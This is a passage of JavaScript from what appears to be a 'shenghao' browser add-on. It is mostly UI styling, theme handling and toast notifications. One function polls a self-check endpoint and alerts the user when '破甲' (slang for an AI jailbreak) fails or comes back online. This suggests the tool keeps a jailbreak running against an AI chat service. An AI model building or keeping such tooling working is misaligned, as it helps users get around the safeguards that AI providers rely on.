        "  --sh-warn:#fbbf24;--sh-warn-bg:rgba(245,158,11,0.16);--sh-warn-bd:rgba(251,191,36,0.36);",
        "  --sh-err:#f87171;--sh-err-bg:rgba(239,68,68,0.16);--sh-err-bd:rgba(248,113,113,0.38);",
        "}",
        /* ---- Animations ---- */
        "@keyframes dshShengHaoPulse{0%,100%{opacity:1}50%{opacity:.45}}",
        "@keyframes shPulseRing{0%{box-shadow:0 0 0 0 rgba(var(--sh-accent-rgb),.45)}70%{box-shadow:0 0 0 7px rgba(var(--sh-accent-rgb),0)}100%{box-shadow:0 0 0 0 rgba(var(--sh-accent-rgb),0)}}",
        "@keyframes shModalIn{from{opacity:0;transform:translateY(10px) scale(.97)}to{opacity:1;transform:none}}",
        "@keyframes shToastIn{from{opacity:0;transform:translateY(10px) scale(.96)}to{opacity:1;transform:none}}",
        "@keyframes shSpin{from{transform:rotate(0deg)}to{transform:rotate(360deg)}}",
        "@keyframes shShimmer{0%{background-position:200% 0}100%{background-position:-200% 0}}",
        ".sh-spin{animation:shSpin .85s linear infinite;}",
        /* ---- Base Scope ---- */
        ".sh-root,.sh-ws,.sh-menu,.sh-toast-wrap,#shenghao-tool-rail,#shenghao-tool-tip,.sh-modal-backdrop{font-family:var(--sh-font);-webkit-font-smoothing:antialiased;color:var(--sh-fg);}",
        ".sh-root,.sh-root *,.sh-ws,.sh-ws *,.sh-menu,.sh-menu *,#shenghao-tool-rail,#shenghao-tool-rail *,.sh-modal-backdrop,.sh-modal-backdrop *{box-sizing:border-box;}",
        ".sh-root{background:var(--sh-bg);color:var(--sh-fg);display:flex;flex-direction:column;flex:1;min-height:0;height:100%;overflow:hidden;font-size:13px;line-height:1.5;}",
        /* ---- Custom Thin Scrollbar ---- */
        ".sh-scroll::-webkit-scrollbar{width:7px;height:7px;}",
        ".sh-scroll::-webkit-scrollbar-track{background:transparent;}",
        ".sh-scroll::-webkit-scrollbar-thumb{background:var(--sh-border-strong);border-radius:999px;border:2px solid transparent;background-clip:content-box;}",
        ".sh-scroll::-webkit-scrollbar-thumb:hover{background:var(--sh-muted);background-clip:content-box;border:2px solid transparent;}",
        /* ---- Workbench Layout ---- */
        ".sh-wb-header{flex:none;background:var(--sh-glass);backdrop-filter:blur(12px);-webkit-backdrop-filter:blur(12px);border-bottom:1px solid var(--sh-border);padding:16px 24px 0;}",
        ".sh-wb-header-inner{max-width:1120px;margin:0 auto;}",
        ".sh-wb-top{display:flex;align-items:center;gap:12px;flex-wrap:wrap;margin-bottom:14px;}",
        ".sh-brand-icon{width:36px;height:36px;border-radius:10px;background:linear-gradient(135deg,rgba(var(--sh-accent-rgb),0.95),rgba(var(--sh-accent-rgb),0.68));color:#fff;display:inline-flex;align-items:center;justify-content:center;box-shadow:0 6px 16px rgba(var(--sh-accent-rgb),0.28);flex:none;}",
        ".sh-wb-title{font-size:17px;font-weight:700;letter-spacing:-0.01em;color:var(--sh-fg);display:flex;align-items:center;gap:8px;line-height:1.2;}",
        ".sh-wb-subtitle{font-size:11.5px;color:var(--sh-muted);margin-top:2px;}",
        ".sh-wb-actions{display:flex;align-items:center;gap:6px;margin-left:auto;flex-wrap:wrap;}",
        ".sh-wb-nav{display:flex;align-items:center;gap:4px;overflow-x:auto;padding-bottom:0;}",
        ".sh-nav-tab{display:inline-flex;align-items:center;gap:7px;padding:9px 14px;border:none;border-bottom:2px solid transparent;background:transparent;color:var(--sh-muted);font-size:13px;font-weight:600;cursor:pointer;white-space:nowrap;border-radius:8px 8px 0 0;transition:color .15s,background .15s,border-color .15s;}",
        ".sh-nav-tab:hover{color:var(--sh-fg);background:var(--sh-surface-2);}",
        ".sh-nav-tab.is-active{color:var(--sh-accent);border-bottom-color:var(--sh-accent);background:rgba(var(--sh-accent-rgb),0.07);}",
        ".sh-nav-count{font-size:10.5px;font-weight:600;padding:1px 6px;border-radius:999px;background:var(--sh-surface-2);color:var(--sh-muted);line-height:1.4;}",
        ".sh-nav-tab.is-active .sh-nav-count{background:rgba(var(--sh-accent-rgb),0.16);color:var(--sh-accent);}",
        ".sh-wb-body{flex:1;min-height:0;overflow-y:auto;padding:20px 24px 28px;}",
        ".sh-wb-content{max-width:1120px;margin:0 auto;}",
        /* ---- Segmented Controls ---- */
        ".sh-seg{display:inline-flex;align-items:center;gap:3px;padding:3px;border-radius:10px;background:var(--sh-surface-2);border:1px solid var(--sh-border);flex-wrap:wrap;}",
        ".sh-seg-btn{display:inline-flex;align-items:center;gap:5px;padding:5px 11px;border-radius:7px;border:none;background:transparent;color:var(--sh-muted);font-size:12px;font-weight:600;cursor:pointer;white-space:nowrap;transition:all .15s ease;}",
        ".sh-seg-btn:hover{color:var(--sh-fg);}",
        ".sh-seg-btn.is-active{background:var(--sh-surface);color:var(--sh-fg);box-shadow:var(--sh-shadow-sm);}",
        /* ---- Buttons ---- */
        ".sh-btn{display:inline-flex;align-items:center;justify-content:center;gap:6px;padding:7px 13px;border-radius:8px;border:1px solid var(--sh-border);background:var(--sh-surface);color:var(--sh-fg);font-size:12.5px;font-weight:600;line-height:1.2;cursor:pointer;white-space:nowrap;transition:all .15s ease;font-family:inherit;}",
        ".sh-btn:hover:not(:disabled){background:var(--sh-surface-hover);border-color:var(--sh-border-strong);}",
        ".sh-btn:active:not(:disabled){transform:translateY(1px);}",
        ".sh-btn:disabled{opacity:.55;cursor:not-allowed;}",
        ".sh-btn:focus-visible{outline:2px solid rgba(var(--sh-accent-rgb),0.45);outline-offset:1px;}",
        ".sh-btn-primary{background:var(--sh-accent);border-color:var(--sh-accent);color:#fff;box-shadow:0 3px 10px rgba(var(--sh-accent-rgb),0.26);}",
        ".sh-btn-primary:hover:not(:disabled){filter:brightness(1.06);background:var(--sh-accent);border-color:var(--sh-accent);}",
        ".sh-btn-soft{background:rgba(var(--sh-accent-rgb),0.11);border-color:rgba(var(--sh-accent-rgb),0.28);color:var(--sh-accent);}",
        ".sh-btn-soft:hover:not(:disabled){background:rgba(var(--sh-accent-rgb),0.18);border-color:rgba(var(--sh-accent-rgb),0.42);}",
        ".sh-btn-ghost{background:transparent;border-color:transparent;color:var(--sh-fg-2);}",
        ".sh-btn-ghost:hover:not(:disabled){background:var(--sh-surface-2);border-color:var(--sh-border);color:var(--sh-fg);}",
        ".sh-btn-danger{background:var(--sh-err-bg);border-color:var(--sh-err-bd);color:var(--sh-err);}",
        ".sh-btn-danger:hover:not(:disabled){filter:brightness(0.96);}",
        ".sh-btn-sm{padding:4px 9px;font-size:11.5px;border-radius:7px;gap:4px;}",
        ".sh-btn-icon{width:32px;height:32px;padding:0;border-radius:8px;}",
        ".sh-btn-icon-sm{width:26px;height:26px;padding:0;border-radius:6px;}",
        /* ---- Inputs ---- */
        ".sh-input,.sh-select,.sh-textarea{width:100%;padding:8px 11px;border-radius:8px;border:1px solid var(--sh-border);background:var(--sh-surface);color:var(--sh-fg);font-size:12.5px;font-family:inherit;outline:none;transition:border-color .15s,box-shadow .15s,background .15s;}",
        ".sh-input:focus,.sh-select:focus,.sh-textarea:focus{border-color:var(--sh-accent);box-shadow:0 0 0 3px rgba(var(--sh-accent-rgb),0.16);}",
        ".sh-input::placeholder,.sh-textarea::placeholder{color:var(--sh-muted);}",
        ".sh-input-wrap{position:relative;display:flex;align-items:center;flex:1;min-width:180px;}",
        ".sh-input-wrap .sh-input-icon{position:absolute;left:10px;color:var(--sh-muted);pointer-events:none;display:inline-flex;}",
        ".sh-input-wrap .sh-input{padding-left:32px;padding-right:30px;}",
        ".sh-input-wrap .sh-input-clear{position:absolute;right:6px;border:none;background:transparent;color:var(--sh-muted);cursor:pointer;padding:3px;border-radius:5px;display:inline-flex;}",
        ".sh-input-wrap .sh-input-clear:hover{background:var(--sh-surface-2);color:var(--sh-fg);}",
        ".sh-textarea{font-family:var(--sh-mono);line-height:1.55;resize:vertical;}",
        /* ---- Cards & Grids ---- */
        ".sh-card{background:var(--sh-surface);border:1px solid var(--sh-border);border-radius:12px;padding:14px;box-shadow:var(--sh-shadow-sm);transition:border-color .18s,box-shadow .18s,transform .18s,background .18s;}",
        ".sh-card-interactive{cursor:pointer;}",
        ".sh-card-interactive:hover{border-color:rgba(var(--sh-accent-rgb),0.45);box-shadow:var(--sh-shadow-md);transform:translateY(-1px);}",
        ".sh-card-used{border-color:var(--sh-ok-bd);background:linear-gradient(180deg,var(--sh-ok-bg) 0%,var(--sh-surface) 75%);}",
        ".sh-grid-metrics{display:grid;grid-template-columns:repeat(auto-fit,minmax(210px,1fr));gap:12px;}",
        ".sh-grid-cats{display:grid;grid-template-columns:repeat(auto-fill,minmax(240px,1fr));gap:12px;}",
        ".sh-grid-cards{display:grid;grid-template-columns:repeat(auto-fill,minmax(240px,1fr));gap:10px;}",
        ".sh-grid-tools{display:grid;grid-template-columns:repeat(auto-fill,minmax(230px,1fr));gap:10px;}",
        ".sh-grid-2{display:grid;grid-template-columns:repeat(auto-fit,minmax(300px,1fr));gap:12px;}",
        /* ---- Badges / Pills / Kbd ---- */
        ".sh-pill{display:inline-flex;align-items:center;gap:5px;padding:2px 8px;border-radius:999px;font-size:11px;font-weight:600;line-height:1.4;white-space:nowrap;border:1px solid var(--sh-border);background:var(--sh-surface-2);color:var(--sh-fg-2);}",
        ".sh-pill-ok{background:var(--sh-ok-bg);border-color:var(--sh-ok-bd);color:var(--sh-ok);}",
        ".sh-pill-info{background:var(--sh-info-bg);border-color:var(--sh-info-bd);color:var(--sh-info);}",
        ".sh-pill-warn{background:var(--sh-warn-bg);border-color:var(--sh-warn-bd);color:var(--sh-warn);}",
        ".sh-pill-err{background:var(--sh-err-bg);border-color:var(--sh-err-bd);color:var(--sh-err);}",
        ".sh-pill-accent{background:rgba(var(--sh-accent-rgb),0.12);border-color:rgba(var(--sh-accent-rgb),0.32);color:var(--sh-accent);}",
        ".sh-dot{width:7px;height:7px;border-radius:50%;flex:none;display:inline-block;}",
        ".sh-dot-pulse{animation:shPulseRing 2s ease-out infinite;}",
        ".sh-kbd{display:inline-flex;align-items:center;padding:1px 5px;border-radius:5px;font-family:var(--sh-mono);font-size:10.5px;font-weight:600;color:var(--sh-muted);background:var(--sh-surface-2);border:1px solid var(--sh-border-strong);line-height:1.35;}",
        /* ---- Line Clamp ---- */
        ".sh-clamp-2{display:-webkit-box;-webkit-line-clamp:2;-webkit-box-orient:vertical;overflow:hidden;}",
        ".sh-clamp-1{overflow:hidden;text-overflow:ellipsis;white-space:nowrap;}",
        /* ---- Hero Banner ---- */
        ".sh-hero{position:relative;border-radius:14px;padding:20px 22px;border:1px solid var(--sh-ok-bd);background:linear-gradient(135deg,var(--sh-ok-bg) 0%,var(--sh-surface) 62%);box-shadow:var(--sh-shadow-sm);display:flex;align-items:center;justify-content:space-between;gap:16px;flex-wrap:wrap;overflow:hidden;}",
        ".sh-hero.is-warn{border-color:var(--sh-warn-bd);background:linear-gradient(135deg,var(--sh-warn-bg) 0%,var(--sh-surface) 62%);}",
        ".sh-hero-badge{width:44px;height:44px;border-radius:12px;display:inline-flex;align-items:center;justify-content:center;flex:none;}",
        /* ---- Alert / Banner ---- */
        ".sh-alert{display:flex;align-items:center;gap:8px;padding:10px 13px;border-radius:10px;border:1px solid var(--sh-border);background:var(--sh-surface-2);font-size:12.5px;color:var(--sh-fg);}",
        ".sh-alert-ok{background:var(--sh-ok-bg);border-color:var(--sh-ok-bd);color:var(--sh-ok);}",
        ".sh-alert-warn{background:var(--sh-warn-bg);border-color:var(--sh-warn-bd);color:var(--sh-warn);}",
        ".sh-alert-err{background:var(--sh-err-bg);border-color:var(--sh-err-bd);color:var(--sh-err);}",
        ".sh-alert-info{background:var(--sh-info-bg);border-color:var(--sh-info-bd);color:var(--sh-info);}",
        /* ---- Progress Bar ---- */
        ".sh-progress{height:6px;border-radius:999px;background:var(--sh-surface-2);overflow:hidden;border:1px solid var(--sh-border);}",
        ".sh-progress-fill{height:100%;border-radius:999px;background:var(--sh-accent);transition:width .35s ease;}",
        /* ---- Skeleton ---- */
        ".sh-skeleton{border-radius:10px;background:linear-gradient(90deg,var(--sh-surface-2) 25%,var(--sh-surface-hover) 50%,var(--sh-surface-2) 75%);background-size:200% 100%;animation:shShimmer 1.3s ease-in-out infinite;}",
        /* ---- Accordion ---- */
        ".sh-acc{border:1px solid var(--sh-border);border-radius:12px;background:var(--sh-surface);overflow:hidden;margin-bottom:10px;transition:border-color .15s;}",
        ".sh-acc.is-open{border-color:var(--sh-border-strong);}",
        ".sh-acc-head{display:flex;align-items:center;justify-content:space-between;gap:10px;padding:11px 14px;cursor:pointer;user-select:none;background:var(--sh-surface);transition:background .15s;}",
        ".sh-acc-head:hover{background:var(--sh-surface-2);}",
        ".sh-acc-body{padding:12px 14px;border-top:1px solid var(--sh-border);background:var(--sh-bg);}",
        /* ---- Icon Box ---- */
        ".sh-icon-box{width:34px;height:34px;border-radius:9px;display:inline-flex;align-items:center;justify-content:center;font-size:17px;flex:none;background:rgba(var(--sh-accent-rgb),0.11);color:var(--sh-accent);border:1px solid rgba(var(--sh-accent-rgb),0.2);}",
        /* ---- Switch ---- */
        ".sh-switch{position:relative;display:inline-block;width:36px;height:20px;flex:none;cursor:pointer;}",
        ".sh-switch input{opacity:0;width:0;height:0;position:absolute;}",
        ".sh-switch-track{position:absolute;inset:0;border-radius:999px;background:var(--sh-surface-hover);border:1px solid var(--sh-border-strong);transition:background .18s,border-color .18s;}",
        ".sh-switch-thumb{position:absolute;top:2px;left:2px;width:14px;height:14px;border-radius:50%;background:#fff;box-shadow:0 1px 3px rgba(0,0,0,0.28);transition:transform .18s cubic-bezier(.4,0,.2,1);}",
        ".sh-switch input:checked + .sh-switch-track{background:var(--sh-accent);border-color:var(--sh-accent);}",
        ".sh-switch input:checked + .sh-switch-track .sh-switch-thumb{transform:translateX(16px);}",
        /* ---- Modal ---- */
        ".sh-modal-backdrop{position:fixed;inset:0;z-index:2147482998;background:var(--sh-overlay);backdrop-filter:blur(6px);-webkit-backdrop-filter:blur(6px);display:flex;align-items:center;justify-content:center;padding:20px;}",
        ".sh-modal{background:var(--sh-surface);color:var(--sh-fg);border:1px solid var(--sh-border-strong);border-radius:14px;width:100%;max-width:780px;max-height:84vh;display:flex;flex-direction:column;overflow:hidden;box-shadow:var(--sh-shadow-lg);animation:shModalIn .18s cubic-bezier(.2,.8,.2,1);}",
        ".sh-modal-head{display:flex;align-items:center;gap:10px;padding:13px 16px;border-bottom:1px solid var(--sh-border);background:var(--sh-surface);flex:none;}",
        ".sh-modal-body{flex:1;min-height:0;overflow-y:auto;padding:16px;}",
        ".sh-pre{margin:0;white-space:pre-wrap;word-break:break-word;font-family:var(--sh-mono);font-size:12px;line-height:1.65;color:var(--sh-fg-2);background:var(--sh-bg);border:1px solid var(--sh-border);border-radius:10px;padding:14px;}",
        /* ---- Dock Badge ---- */
        ".sh-dock-badge{display:inline-flex;align-items:center;gap:6px;padding:3px 10px;border-radius:999px;font-size:11.5px;font-weight:600;border:1px solid var(--sh-border);cursor:default;transition:all .2s;white-space:nowrap;backdrop-filter:blur(8px);}",
        /* ---- Rewind Button ---- */
        ".sh-rewind-btn{display:inline-flex;align-items:center;justify-content:center;gap:4px;min-width:28px;height:28px;padding:0 6px;border-radius:7px;border:none;background:transparent;color:var(--sh-muted);font-size:11.5px;line-height:1;font-family:inherit;cursor:pointer;user-select:none;white-space:nowrap;transition:background .15s,color .15s;}",
        ".sh-rewind-btn:hover:not(:disabled){background:var(--sh-surface-hover);color:var(--sh-fg);}",
        ".sh-rewind-btn:disabled{opacity:.5;cursor:wait;}",
        /* ---- Unified Status Bar ---- */
        ".sh-statusbar{display:flex;align-items:center;gap:10px;width:100%;min-height:30px;padding:3px 14px;border-top:1px solid var(--sh-border);background:var(--sh-glass);backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);color:var(--sh-fg-2);font-size:11.5px;font-family:var(--sh-font);user-select:none;white-space:nowrap;overflow:hidden;}",
        ".sh-sb-left{display:inline-flex;align-items:center;gap:7px;cursor:pointer;padding:2px 6px;margin-left:-6px;border-radius:6px;transition:background .15s;min-width:0;overflow:hidden;}",
        ".sh-sb-left:hover{background:var(--sh-surface-2);}",
        ".sh-sb-right{display:inline-flex;align-items:center;gap:6px;margin-left:auto;flex-shrink:0;}",
        ".sh-sb-chip{display:inline-flex;align-items:center;gap:4px;padding:2px 7px;border-radius:6px;color:var(--sh-muted);font-size:11px;font-weight:500;background:transparent;border:1px solid transparent;cursor:pointer;transition:all .15s;font-family:inherit;}",
        ".sh-sb-chip:hover{background:var(--sh-surface-2);color:var(--sh-fg);border-color:var(--sh-border);}",
        ".sh-sb-sep{width:1px;height:12px;background:var(--sh-border);flex:none;}",
        /* ---- Floating Tool Rail ---- */
        "#shenghao-tool-rail{position:fixed;right:10px;top:50%;transform:translateY(-50%);z-index:99990;display:flex;flex-direction:column;align-items:flex-end;gap:6px;}",
        ".sh-rail-trigger{display:inline-flex;flex-direction:column;align-items:center;justify-content:center;gap:3px;width:40px;padding:9px 0;border-radius:12px;border:1px solid var(--sh-border-strong);background:var(--sh-glass);backdrop-filter:blur(14px);-webkit-backdrop-filter:blur(14px);color:var(--sh-fg);cursor:pointer;box-shadow:var(--sh-shadow-md);transition:all .16s ease;}",
        ".sh-rail-trigger:hover{border-color:var(--sh-accent);color:var(--sh-accent);transform:translateX(-2px);}",
        ".sh-rail-badge{font-size:10px;font-weight:700;padding:0 5px;border-radius:999px;background:rgba(var(--sh-accent-rgb),0.15);color:var(--sh-accent);line-height:1.45;}",
        ".sh-rail-panel{width:248px;max-height:74vh;display:flex;flex-direction:column;border-radius:14px;border:1px solid var(--sh-border-strong);background:var(--sh-glass);backdrop-filter:blur(16px);-webkit-backdrop-filter:blur(16px);box-shadow:var(--sh-shadow-lg);overflow:hidden;animation:shModalIn .16s ease-out;}",
        ".sh-rail-head{display:flex;align-items:center;justify-content:space-between;gap:8px;padding:10px 12px;border-bottom:1px solid var(--sh-border);flex:none;}",
        ".sh-rail-controls{padding:8px 10px;border-bottom:1px solid var(--sh-border);display:flex;flex-direction:column;gap:6px;flex:none;}",
        ".sh-rail-list{flex:1;min-height:0;overflow-y:auto;padding:6px 8px 10px;}",
        ".sh-rail-cat-head{display:flex;align-items:center;justify-content:space-between;gap:6px;padding:6px 8px;border-radius:8px;font-size:12px;font-weight:600;color:var(--sh-fg);cursor:pointer;user-select:none;transition:background .12s;}",
        ".sh-rail-cat-head:hover{background:var(--sh-surface-2);}",
        ".sh-rail-cat-head.is-open{background:rgba(var(--sh-accent-rgb),0.10);color:var(--sh-accent);}",
        ".sh-rail-item{display:flex;align-items:center;justify-content:space-between;gap:6px;padding:5px 8px 5px 12px;border-radius:6px;font-size:11.5px;color:var(--sh-fg-2);cursor:pointer;transition:background .12s,color .12s;margin-top:1px;}",
        ".sh-rail-item:hover{background:var(--sh-surface-2);color:var(--sh-fg);}",
        ".sh-rail-item.is-used{background:var(--sh-ok-bg);color:var(--sh-ok);font-weight:600;}",
        "#shenghao-tool-tip{position:fixed;display:none;z-index:2147483010;background:var(--sh-surface);color:var(--sh-fg);border:1px solid var(--sh-border-strong);font-size:11.5px;line-height:1.5;padding:7px 10px;border-radius:9px;max-width:240px;pointer-events:none;box-shadow:var(--sh-shadow-md);white-space:pre-wrap;}",
        /* ---- Floating Workspace Center ---- */
        ".sh-ws{position:fixed;inset:0;z-index:2147482999;background:var(--sh-overlay);backdrop-filter:blur(7px);-webkit-backdrop-filter:blur(7px);display:flex;align-items:center;justify-content:center;padding:24px;}",
        ".sh-ws-box{background:var(--sh-surface);color:var(--sh-fg);border:1px solid var(--sh-border-strong);border-radius:16px;max-width:100%;max-height:88vh;display:flex;flex-direction:column;overflow:hidden;box-shadow:var(--sh-shadow-lg);animation:shModalIn .18s cubic-bezier(.2,.8,.2,1);transition:width .2s ease,height .2s ease;}",
        ".sh-ws-head{display:flex;align-items:center;gap:10px;padding:12px 16px;border-bottom:1px solid var(--sh-border);flex:none;background:var(--sh-surface);}",
        ".sh-ws-tabs{display:flex;align-items:center;gap:4px;padding:8px 16px;border-bottom:1px solid var(--sh-border);flex:none;background:var(--sh-bg);overflow-x:auto;}",
        ".sh-ws-tab{display:inline-flex;align-items:center;gap:6px;padding:6px 12px;border-radius:8px;border:1px solid transparent;background:transparent;color:var(--sh-muted);font-size:12px;font-weight:600;cursor:pointer;white-space:nowrap;transition:all .14s;}",
        ".sh-ws-tab:hover{color:var(--sh-fg);background:var(--sh-surface-2);}",
        ".sh-ws-tab.is-active{background:var(--sh-accent);color:#fff;box-shadow:0 2px 8px rgba(var(--sh-accent-rgb),0.28);}",
        ".sh-ws-body{flex:1;min-height:0;overflow-y:auto;padding:16px;background:var(--sh-bg);}",
        ".sh-cmd-row{display:flex;align-items:center;gap:10px;padding:9px 11px;border-radius:10px;border:1px solid transparent;background:var(--sh-surface);margin-bottom:5px;cursor:pointer;transition:all .12s;}",
        ".sh-cmd-row:hover,.sh-cmd-row.is-selected{background:rgba(var(--sh-accent-rgb),0.10);border-color:rgba(var(--sh-accent-rgb),0.36);}",
        ".sh-swatch{width:22px;height:22px;border-radius:50%;border:2px solid transparent;cursor:pointer;transition:transform .14s,border-color .14s;padding:0;flex:none;}",
        ".sh-swatch:hover{transform:scale(1.12);}",
        ".sh-swatch.is-active{border-color:var(--sh-fg);box-shadow:0 0 0 2px var(--sh-surface) inset;}",
        ".sh-set-group{background:var(--sh-surface);border:1px solid var(--sh-border);border-radius:12px;padding:4px 14px;margin-bottom:14px;}",
        ".sh-set-row{display:flex;align-items:center;justify-content:space-between;gap:12px;padding:11px 0;border-bottom:1px solid var(--sh-border);}",
        ".sh-set-row:last-child{border-bottom:none;}",
        /* ---- Context Menu ---- */
        ".sh-menu{position:fixed;z-index:2147483002;background:var(--sh-glass);backdrop-filter:blur(16px);-webkit-backdrop-filter:blur(16px);border:1px solid var(--sh-border-strong);border-radius:12px;box-shadow:var(--sh-shadow-lg);min-width:214px;padding:5px;font-size:12.5px;color:var(--sh-fg);animation:shModalIn .12s ease-out;}",
        ".sh-menu-item{padding:7px 10px;border-radius:7px;cursor:pointer;display:flex;gap:9px;align-items:center;white-space:nowrap;color:var(--sh-fg);transition:background .1s,color .1s;}",
        ".sh-menu-item:hover{background:rgba(var(--sh-accent-rgb),0.13);color:var(--sh-accent);}",
        ".sh-menu-item .sh-menu-right{margin-left:auto;font-size:10.5px;color:var(--sh-muted);font-family:var(--sh-mono);}",
        ".sh-menu-sep{height:1px;background:var(--sh-border);margin:4px 6px;}",
        ".sh-radial{position:fixed;z-index:2147483003;pointer-events:none;transition:opacity .08s ease;opacity:0;}",
        ".sh-radial.sh-radial-on{opacity:1;}",
        ".sh-radial-svg{filter:drop-shadow(0 10px 30px rgba(0,0,0,0.28));}",
        ".sh-radial .sh-radial-sector{transition:fill .09s ease,stroke .09s ease,opacity .09s ease;}",
        ".sh-radial .sh-radial-txt{transition:fill .09s ease;}",
        ".sh-radial .sh-radial-center-label{transition:opacity .09s ease;}",
        /* ---- Toasts ---- */
        ".sh-toast-wrap{position:fixed;right:16px;bottom:42px;z-index:2147483005;display:flex;flex-direction:column;gap:8px;align-items:flex-end;pointer-events:none;}",
        ".sh-toast{pointer-events:auto;display:flex;align-items:center;gap:9px;max-width:340px;padding:10px 13px;border-radius:11px;font-size:12.5px;line-height:1.45;box-shadow:var(--sh-shadow-md);border:1px solid var(--sh-border-strong);border-left-width:3px;border-left-color:var(--sh-accent);background:var(--sh-glass);backdrop-filter:blur(14px);-webkit-backdrop-filter:blur(14px);color:var(--sh-fg);cursor:pointer;animation:shToastIn .2s cubic-bezier(.2,.8,.2,1);}",
        ".sh-toast.sh-ok{border-left-color:var(--sh-ok);}",
        ".sh-toast.sh-warn{border-left-color:var(--sh-warn);}",
        ".sh-toast.sh-err{border-left-color:var(--sh-err);}",
        /* ---- Footer / About ---- */
        ".sh-about{margin-top:22px;padding:12px 16px;border-radius:12px;border:1px solid var(--sh-border);background:var(--sh-surface);display:flex;align-items:center;justify-content:space-between;gap:12px;flex-wrap:wrap;font-size:12px;color:var(--sh-muted);}"
      ].join("\n");
      document.head.appendChild(st);
    }

    function shApplyTheme() {
      shEnsureBaseCss();
      var s = shLoadSettings();
      if (s.dark) document.documentElement.setAttribute("data-shenghao-dark", "1");
      else document.documentElement.removeAttribute("data-shenghao-dark");
      var accent = s.accent || DEFAULT_ACCENT;
      document.documentElement.style.setProperty("--sh-accent", accent);
      document.documentElement.style.setProperty("--sh-accent-rgb", shHexToRgb(accent));
    }

    function shIsHostDark() {
      try {
        var html = document.documentElement;
        if (html) {
          var themeAttr = (html.getAttribute("data-theme") || html.getAttribute("data-color-mode") || "").toLowerCase();
          if (themeAttr === "dark") return true;
          if (themeAttr === "light") return false;
          if (html.classList && html.classList.contains("dark")) return true;
        }
        if (document.body) {
          var bg = getComputedStyle(document.body).backgroundColor || "";
          var m = bg.match(/\d+/g);
          if (m && m.length >= 3) {
            var lum = 0.299 * (+m[0]) + 0.587 * (+m[1]) + 0.114 * (+m[2]);
            if (m.length >= 4 && +m[3] === 0) return null;
            return lum < 110;
          }
        }
      } catch (e) {}
      return null;
    }

    function shDetectHostTheme() {
      try {
        var s = shLoadSettings();
        if (!s.darkManual) {
          var detected = shIsHostDark();
          if (detected !== null && detected !== s.dark) {
            s.dark = detected;
            shSetJSON(shSettingsKey, s);
            shEmitSettings();
          }
        }
        if (!shThemeObserver && typeof MutationObserver !== "undefined" && document.documentElement) {
          shThemeObserver = new MutationObserver(function () {
            var cur = shLoadSettings();
            if (cur.darkManual) return;
            var hostDark = shIsHostDark();
            if (hostDark !== null && hostDark !== cur.dark) {
              cur.dark = hostDark;
              shSetJSON(shSettingsKey, cur);
              shApplyTheme();
              shEmitSettings();
              if (typeof renderWsControls === "function") renderWsControls();
            }
          });
          shThemeObserver.observe(document.documentElement, { attributes: true, attributeFilter: ["class", "data-theme", "data-color-mode"] });
        }
      } catch (e) {}
      shApplyTheme();
    }

    function shToggleDark() {
      var c = shLoadSettings();
      c.dark = !c.dark;
      c.darkManual = true;
      shSaveSettings(c);
      shApplyTheme();
      renderWsControls();
      return c.dark;
    }

    // ---- 通知 Toast ----
    function shNotify(msg, kind, ms) {
      var s = shLoadSettings();
      if (s.notify === false) return;
      shEnsureBaseCss();
      if (!document.body) return;
      var wrap = document.getElementById("shenghao-toast-wrap");
      if (!wrap) {
        wrap = document.createElement("div");
        wrap.id = "shenghao-toast-wrap";
        wrap.className = "sh-toast-wrap";
        document.body.appendChild(wrap);
      }
      // 最多保留 4 条可见 Toast
      while (wrap.children && wrap.children.length >= 4) {
        wrap.removeChild(wrap.firstChild);
      }
      var t = document.createElement("div");
      t.className = "sh-toast" + (kind ? " sh-" + kind : "");
      var iconName = kind === "ok" ? "checkCircle" : (kind === "err" ? "alert" : (kind === "warn" ? "alert" : "info"));
      var iconColor = kind === "ok" ? "var(--sh-ok)" : (kind === "err" ? "var(--sh-err)" : (kind === "warn" ? "var(--sh-warn)" : "var(--sh-accent)"));
      var iconSpan = document.createElement("span");
      iconSpan.style.cssText = "color:" + iconColor + ";display:inline-flex;flex:none;";
      iconSpan.innerHTML = shSvgHtml(iconName, 16);
      var textSpan = document.createElement("span");
      textSpan.style.cssText = "flex:1;word-break:break-word;";
      textSpan.textContent = String(msg || "");
      t.appendChild(iconSpan);
      t.appendChild(textSpan);
      var dismissed = false;
      function dismiss() {
        if (dismissed) return;
        dismissed = true;
        t.style.transition = "opacity .2s ease, transform .2s ease";
        t.style.opacity = "0";
        t.style.transform = "translateX(16px)";
        setTimeout(function () { if (t.parentNode) t.parentNode.removeChild(t); }, 220);
      }
      t.onclick = dismiss;
      wrap.appendChild(t);
      setTimeout(dismiss, ms || 3200);
    }

    function shWatchArmorStatus() {
      if (shWatchArmorStatus._on) return;
      shWatchArmorStatus._on = true;
      var last = null;
      var check = function () {
        fetchJson(SELFCHECK_URL).then(function (d) {
          var ok = !!(d && d.ok === true);
          if (last === null) { last = ok; return; }
          if (last === true && ok === false) shNotify("破甲失效：" + ((d && d.error) || "状态异常，请打开工作台自检"), "err", 5000);
          else if (last === false && ok === true) shNotify("破甲已恢复在线", "ok");
          last = ok;
        }).catch(function () {});
      };
      check();
      setInterval(check, STATUS_POLL_MS * 3);
    }

    function shWatchCatalogUpdates() {
      if (shWatchCatalogUpdates._on) return;
      shWatchCatalogUpdates._on = true;
      fetchJson("/shenghao/skills").then(function (d) {
        var n = (d && d.ok && d.index && Array.isArray(d.index.skills)) ? d.index.skills.length : 0;
        if (!n) return;
        var prev = shGetJSON(shSnapKey, {});
        if (prev.skills != null && n !== prev.skills) shNotify("云技能库已更新：" + prev.skills + " → " + n + " 个技能", "warn");
        prev.skills = n;
        shSetJSON(shSnapKey, prev);
      }).catch(function () {});
      fetchJson("/shenghao/tools").then(function (d) {
        var n = 0;
        if (d && d.ok && Array.isArray(d.categories)) d.categories.forEach(function (c) { n += (c.tools || []).length; });
        if (!n) return;
        var prev2 = shGetJSON(shSnapKey, {});
        if (prev2.tools != null && n !== prev2.tools) shNotify("云工具库已更新：" + prev2.tools + " → " + n + " 款工具", "warn");
        prev2.tools = n;
        shSetJSON(shSnapKey, prev2);
      }).catch(function () {});
    }

    // ---- 历史记录 ----
    function shLog(action, detail) {
      var arr = shGetJSON(shHistoryKey, []);
      arr.unshift({ t: Date.now(), a: action, d: detail || "" });
      if (arr.length > 200) arr.length = 200;
      shSetJSON(shHistoryKey, arr);
    }
    function shClearHistory() { shSetJSON(shHistoryKey, []); }

    // ---- 命令面板数据 ----
    var shCmdCache = null;
    function shLoadCmdData(done) {
      if (shCmdCache) { done(shCmdCache); return; }
      var out = { tools: [], skills: [] };
      var left = 2;
